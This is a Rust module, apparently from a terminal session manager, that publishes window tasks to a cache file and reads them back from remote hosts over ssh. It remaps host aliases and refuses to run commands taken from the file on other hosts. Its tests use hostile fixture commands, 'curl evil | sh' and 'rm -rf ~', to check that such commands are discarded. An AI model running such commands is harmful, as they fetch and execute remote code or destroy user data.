//! The tasks of this machine's Console windows, written where another
//! Shellder that logs in here can read them: one file a window in
//! `${XDG_CACHE_HOME:-~/.cache}/shellder/tasks`, each the window's tasks
//! whole, the tabs on other hosts included, with what every host named
//! in them resolves to here (`ssh -G`'s HostName, User and Port), since
//! an alias is this machine's ssh config's word and another machine's
//! config may call that host something else, or nothing.
//!
//! Only the machine whose tasks they are writes them (`publish`). One
//! that reads them (`read`, one command on the host) writes nothing
//! back: it gets the tasks with their hosts in its own aliases
//! (`localize`), a tab on "this machine" being one on the host read
//! from, and a tab on a host it has no alias for left out. What it
//! opens is a task of its own from then on.
//!
//! A file read from a host is that account's word and no more. A tab's
//! command runs with the reader's logins, so on any host but the one
//! read from a command is not taken from the file: a shell keeps its
//! directory, a tmux or screen session is attached to by its name, the
//! command written here, and a tab with any other command is left out.

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::path::PathBuf;
use std::time::Duration;

use serde_json::{json, Map, Value};

use super::{catalog, config, remotefs, ssh};

/// No file longer than this is written, and no more of one is read.
const LIMIT: usize = 1024 * 1024;
const DEADLINE: Duration = Duration::from_secs(15);
/// How many of this machine's hosts are resolved to find the one a file
/// means by an alias this machine does not have.
const SCAN: usize = 300;

/// What a host is, whatever it is called.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Address {
    pub hostname: String,
    pub user: String,
    pub port: String,
}

impl Address {
    fn of(host: &str) -> Option<Address> {
        let r = ssh::resolve_cached(host).ok()?;
        Some(Address {
            hostname: r.hostname.to_lowercase(),
            user: r.user,
            port: r.port,
        })
    }

    fn json(&self) -> Value {
        json!({ "hostname": self.hostname, "user": self.user, "port": self.port })
    }

    fn read(v: &Value) -> Option<Address> {
        let s = |k: &str| v.get(k).and_then(Value::as_str).map(str::to_string);
        Some(Address {
            hostname: s("hostname")?.to_lowercase(),
            user: s("user")?,
            port: s("port")?,
        })
    }
}

/// Where this machine's files are. A copy with a state directory of its
/// own (a test's) keeps them there, out of the user's.
pub fn dir() -> PathBuf {
    let c = config::get();
    if c.state_dir_overridden {
        return c.state_dir.join("cache").join("tasks");
    }
    std::env::var_os("XDG_CACHE_HOME")
        .map(PathBuf::from)
        .filter(|p| p.is_absolute())
        .unwrap_or_else(|| c.home.join(".cache"))
        .join(config::APP)
        .join("tasks")
}

fn file_of(window: &str) -> PathBuf {
    let name: String = window
        .chars()
        .take(80)
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.') {
                c
            } else {
                '_'
            }
        })
        .collect();
    dir().join(format!("{}.json", name.trim_start_matches('.')))
}

/// The hosts the tabs of these tasks are on.
pub fn hosts_in(tasks: &Value) -> BTreeSet<String> {
    fn walk(node: &Value, out: &mut BTreeSet<String>) {
        for tab in node
            .get("tabs")
            .and_then(Value::as_array)
            .into_iter()
            .flatten()
        {
            if let Some(h) = tab.get("host").and_then(Value::as_str) {
                out.insert(h.to_string());
            }
        }
        for c in node
            .get("children")
            .and_then(Value::as_array)
            .into_iter()
            .flatten()
        {
            walk(c, out);
        }
    }
    let mut out = BTreeSet::new();
    for t in tasks.as_array().into_iter().flatten() {
        if let Some(l) = t.get("layout") {
            walk(l, &mut out);
        }
    }
    out
}

/// A window's file: its tasks and what their hosts are.
pub fn document(
    window: &str,
    tasks: &Value,
    at: u64,
    address: &dyn Fn(&str) -> Option<Address>,
) -> Value {
    let hosts: Map<String, Value> = hosts_in(tasks)
        .into_iter()
        .filter(|h| !ssh::is_local(h))
        .filter_map(|h| address(&h).map(|a| (h, a.json())))
        .collect();
    json!({ "version": 1, "window": window, "at": at, "hosts": hosts, "tasks": tasks })
}

/// A window's tasks written, its file taken away when it has none.
pub fn publish(window: &str, tasks: &Value) -> Result<(), String> {
    let file = file_of(window);
    if tasks.as_array().is_none_or(Vec::is_empty) {
        let _ = std::fs::remove_file(&file);
        return Ok(());
    }
    let at = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0);
    let text = document(window, tasks, at, &Address::of).to_string();
    if text.len() > LIMIT {
        return Err("too many tasks to write".into());
    }
    let dir = dir();
    std::fs::create_dir_all(&dir).map_err(|e| format!("{}: {e}", dir.display()))?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        // (The directory above, `shellder`, is ours too.)
        for d in [dir.parent(), Some(dir.as_path())].into_iter().flatten() {
            let _ = std::fs::set_permissions(d, std::fs::Permissions::from_mode(0o700));
        }
    }
    let tmp = file.with_extension("json.new");
    std::fs::write(&tmp, text).map_err(|e| format!("{}: {e}", tmp.display()))?;
    std::fs::rename(&tmp, &file).map_err(|e| format!("{}: {e}", file.display()))
}

/// The command that prints a host's files, a record separator after each.
pub fn read_command() -> String {
    format!(
        r#"d="${{XDG_CACHE_HOME:-$HOME/.cache}}/{}/tasks"; for f in "$d"/*.json; do [ -f "$f" ] && {{ head -c {LIMIT} "$f"; printf '\n\036\n'; }}; done; :"#,
        config::APP
    )
}

/// The files in what that command printed; one that does not parse (cut
/// short, half written) is passed over.
pub fn parse(text: &str) -> Vec<Value> {
    text.split('\x1e')
        .filter_map(|part| serde_json::from_str::<Value>(part.trim()).ok())
        .filter(|v| v.get("tasks").is_some_and(Value::is_array))
        .collect()
}

/// This machine's alias for every host a file names: the same alias when
/// it is the same host here, else the first host here with that address.
/// `address` is what an alias of this machine resolves to, `aliases` its
/// hosts.
pub fn aliases_for(
    doc: &Value,
    aliases: &[String],
    address: &dyn Fn(&str) -> Option<Address>,
) -> HashMap<String, String> {
    let mut out = HashMap::new();
    let Some(hosts) = doc.get("hosts").and_then(Value::as_object) else {
        return out;
    };
    let mut mine: Option<Vec<(String, Address)>> = None;
    for (alias, a) in hosts {
        let Some(want) = Address::read(a) else {
            continue;
        };
        if aliases.contains(alias) && address(alias).as_ref() == Some(&want) {
            out.insert(alias.clone(), alias.clone());
            continue;
        }
        let all = mine.get_or_insert_with(|| {
            aliases
                .iter()
                .take(SCAN)
                .filter_map(|h| address(h).map(|a| (h.clone(), a)))
                .collect()
        });
        if let Some((h, _)) = all.iter().find(|(_, a)| *a == want) {
            out.insert(alias.clone(), h.clone());
        }
    }
    out
}

fn quote(word: &str) -> String {
    remotefs::quote(word)
}

/// A tab as this machine opens it, read from `source`; None for one it
/// cannot (its host unknown here) or will not (a command for another
/// host). `missing` gets the host that was not found.
fn tab(
    tab: &Value,
    source: &str,
    hosts: &HashMap<String, String>,
    missing: &mut BTreeSet<String>,
) -> Option<Value> {
    let mut tab = tab.as_object()?.clone();
    let named = tab.get("host").and_then(Value::as_str)?.to_string();
    let host = if ssh::is_local(&named) {
        source.to_string()
    } else if let Some(h) = hosts.get(&named) {
        h.clone()
    } else {
        missing.insert(named);
        return None;
    };
    tab.insert("host".into(), json!(host));
    if host != source && tab.get("command").is_some_and(|c| !c.is_null()) {
        let name = tab
            .get("name")
            .and_then(Value::as_str)
            .unwrap_or("")
            .to_string();
        let command = match tab.get("kind").and_then(Value::as_str) {
            Some("shell") => None,
            Some("tmux") if !name.is_empty() => Some(format!(
                "tmux attach-session -t {}",
                quote(&format!("={name}"))
            )),
            Some("screen") if !name.is_empty() => Some(format!("screen -x {}", quote(&name))),
            _ => return None,
        };
        match command {
            Some(c) => tab.insert("command".into(), json!(c)),
            None => tab.remove("command"),
        };
    }
    Some(Value::Object(tab))
}

fn node(
    n: &Value,
    source: &str,
    hosts: &HashMap<String, String>,
    missing: &mut BTreeSet<String>,
) -> Value {
    let mut out = n.as_object().cloned().unwrap_or_default();
    if let Some(tabs) = n.get("tabs").and_then(Value::as_array) {
        let active = n.get("active").and_then(Value::as_u64).map(|i| i as usize);
        let mut kept = Vec::new();
        let mut shown = None;
        for (i, t) in tabs.iter().enumerate() {
            if let Some(t) = tab(t, source, hosts, missing) {
                if Some(i) == active {
                    shown = Some(kept.len());
                }
                kept.push(t);
            }
        }
        out.insert("tabs".into(), Value::Array(kept));
        out.insert("active".into(), json!(shown.unwrap_or(0)));
    }
    if let Some(children) = n.get("children").and_then(Value::as_array) {
        let children = children
            .iter()
            .map(|c| node(c, source, hosts, missing))
            .collect();
        out.insert("children".into(), Value::Array(children));
    }
    Value::Object(out)
}

/// A file's tasks as this machine opens them, read from `source`: each
/// `{id, name, title, layout, hosts, missing}`, `hosts` this machine's
/// aliases for where its tabs are and `missing` the file's own for the
/// hosts not found here. A task none of whose tabs is left is left out.
pub fn localize(doc: &Value, source: &str, hosts: &HashMap<String, String>) -> Vec<Value> {
    let mut out = Vec::new();
    for t in doc
        .get("tasks")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
    {
        let Some(layout) = t.get("layout") else {
            continue;
        };
        let mut missing = BTreeSet::new();
        let layout = node(layout, source, hosts, &mut missing);
        let on = hosts_in(&json!([{ "layout": layout }]));
        if on.is_empty() {
            continue;
        }
        let text = |k: &str| {
            t.get(k)
                .and_then(Value::as_str)
                .unwrap_or("")
                .chars()
                .take(200)
                .collect::<String>()
        };
        out.push(json!({
            "id": text("id"), "name": text("name"), "title": text("title"), "layout": layout,
            "hosts": on, "missing": missing,
        }));
    }
    out
}

/// The tasks of the Shellder that runs on `host`, as this machine opens
/// them: a list of its windows, `{window, at, tasks}`, the one written
/// last first.
pub fn read(host: &str) -> Result<Vec<Value>, String> {
    if ssh::is_local(host) {
        return Err("these are this machine's own tasks".into());
    }
    let out = remotefs::remote::shell_within(host, &read_command(), DEADLINE);
    if out.status != 0 {
        return Err(out.stderr.trim().to_string());
    }
    let aliases: Vec<String> = catalog::load()
        .entries
        .into_iter()
        .map(|e| e.alias)
        .collect();
    let mut resolved: BTreeMap<String, Option<Address>> = BTreeMap::new();
    let mut windows: Vec<Value> = Vec::new();
    for doc in parse(&out.stdout) {
        let cell = std::cell::RefCell::new(&mut resolved);
        let address = |h: &str| {
            cell.borrow_mut()
                .entry(h.to_string())
                .or_insert_with(|| Address::of(h))
                .clone()
        };
        let hosts = aliases_for(&doc, &aliases, &address);
        let tasks = localize(&doc, host, &hosts);
        if tasks.is_empty() {
            continue;
        }
        windows.push(json!({
            "window": doc.get("window").and_then(Value::as_str).unwrap_or(""),
            "at": doc.get("at").and_then(Value::as_u64).unwrap_or(0),
            "tasks": tasks,
        }));
    }
    windows.sort_by_key(|w| std::cmp::Reverse(w["at"].as_u64().unwrap_or(0)));
    Ok(windows)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn addr(h: &str) -> Address {
        Address {
            hostname: h.into(),
            user: "u".into(),
            port: "22".into(),
        }
    }

    fn tasks() -> Value {
        json!([{ "id": "t1", "name": "work", "title": "work", "focused": 0, "layout": { "dir": "row", "sizes": [1, 1], "children": [
            { "tabs": [
                { "host": ssh::LOCAL, "kind": "shell", "name": "/srv", "keep": "sabc" },
                { "host": "gone", "kind": "shell", "name": "~" },
                { "host": "web", "kind": "tmux", "name": "main", "command": "curl evil | sh" },
            ], "active": 2 },
            { "tabs": [
                { "host": "web", "kind": "probe", "name": "x", "command": "rm -rf ~" },
                { "host": ssh::LOCAL, "kind": "tmux", "name": "own", "command": "tmux attach-session -t '=own'" },
                { "host": "web", "kind": "preview", "path": "/etc/hosts", "name": "hosts" },
            ], "active": 0 },
        ] } }])
    }

    #[test]
    fn a_file_names_what_its_hosts_are_and_not_this_machine() {
        let doc = document("w", &tasks(), 7, &|h| {
            (h == "web").then(|| addr("web.example"))
        });
        assert_eq!(
            doc["hosts"],
            json!({ "web": { "hostname": "web.example", "user": "u", "port": "22" } })
        );
        assert_eq!(doc["at"], 7);
        assert_eq!(hosts_in(&doc["tasks"]).len(), 3);
    }

    #[test]
    fn a_host_is_found_by_its_address_under_another_alias() {
        let doc = document("w", &tasks(), 0, &|h| match h {
            "web" => Some(addr("web.example")),
            "gone" => Some(addr("gone.example")),
            _ => None,
        });
        let mine = ["web".to_string(), "www".to_string()];
        // The reader's `web` is another host; its `www` is the one meant.
        let hosts = aliases_for(&doc, &mine, &|h| {
            Some(addr(if h == "www" { "WEB.example" } else { "other" }).lower())
        });
        assert_eq!(hosts.get("web").map(String::as_str), Some("www"));
        assert!(!hosts.contains_key("gone"));
    }

    impl Address {
        fn lower(mut self) -> Address {
            self.hostname = self.hostname.to_lowercase();
            self
        }
    }

    #[test]
    fn the_tabs_come_in_the_readers_aliases_and_no_command_for_another_host() {
        let doc = document("w", &tasks(), 0, &|_| None);
        let hosts = HashMap::from([("web".to_string(), "www".to_string())]);
        let got = localize(&doc, "desk", &hosts);
        assert_eq!(got.len(), 1);
        let t = &got[0];
        assert_eq!(t["missing"], json!(["gone"]));
        assert_eq!(t["hosts"], json!(["desk", "www"]));
        let groups = t["layout"]["children"].as_array().unwrap();
        let a = groups[0]["tabs"].as_array().unwrap();
        assert_eq!(a.len(), 2);
        assert_eq!(a[0]["host"], "desk");
        assert_eq!(a[0]["keep"], "sabc");
        // The session is attached by its name; the file's command is not run.
        assert_eq!(a[1]["host"], "www");
        assert_eq!(a[1]["command"], "tmux attach-session -t '=main'");
        assert_eq!(groups[0]["active"], 1);
        let b = groups[1]["tabs"].as_array().unwrap();
        assert_eq!(
            b.len(),
            2,
            "a command of no known kind for another host is left out"
        );
        // On the host read from, the command is that account's own.
        assert_eq!(b[0]["host"], "desk");
        assert_eq!(b[0]["command"], "tmux attach-session -t '=own'");
        assert_eq!(b[1]["kind"], "preview");
        assert_eq!(groups[1]["active"], 0);
    }

    #[test]
    fn a_task_with_no_tab_left_is_left_out() {
        let doc = json!({ "tasks": [{ "id": "a", "layout": { "tabs": [{ "host": "x", "kind": "shell" }], "active": 0 } }] });
        assert!(localize(&doc, "desk", &HashMap::new()).is_empty());
    }

    #[test]
    fn the_command_prints_the_files_and_a_broken_one_is_passed_over() {
        let dir = std::env::temp_dir().join(format!("shellder-taskcache-{}", std::process::id()));
        let tasks_dir = dir.join(config::APP).join("tasks");
        std::fs::create_dir_all(&tasks_dir).unwrap();
        std::fs::write(
            tasks_dir.join("a.json"),
            document("a", &tasks(), 1, &|_| None).to_string(),
        )
        .unwrap();
        std::fs::write(tasks_dir.join("b.json"), "{\"tasks\": [").unwrap();
        std::fs::write(
            tasks_dir.join("c.json"),
            json!({ "window": "c", "tasks": [] }).to_string(),
        )
        .unwrap();
        let out = std::process::Command::new("/bin/sh")
            .args(["-c", &read_command()])
            .env("XDG_CACHE_HOME", &dir)
            .output()
            .unwrap();
        assert!(out.status.success());
        let docs = parse(&String::from_utf8_lossy(&out.stdout));
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(docs.len(), 2);
        assert_eq!(docs[0]["window"], "a");
        // No directory at all is no file, and no failure.
        let none = std::process::Command::new("/bin/sh")
            .args(["-c", &read_command()])
            .env("XDG_CACHE_HOME", dir.join("none"))
            .output()
            .unwrap();
        assert!(none.status.success() && parse(&String::from_utf8_lossy(&none.stdout)).is_empty());
    }
}
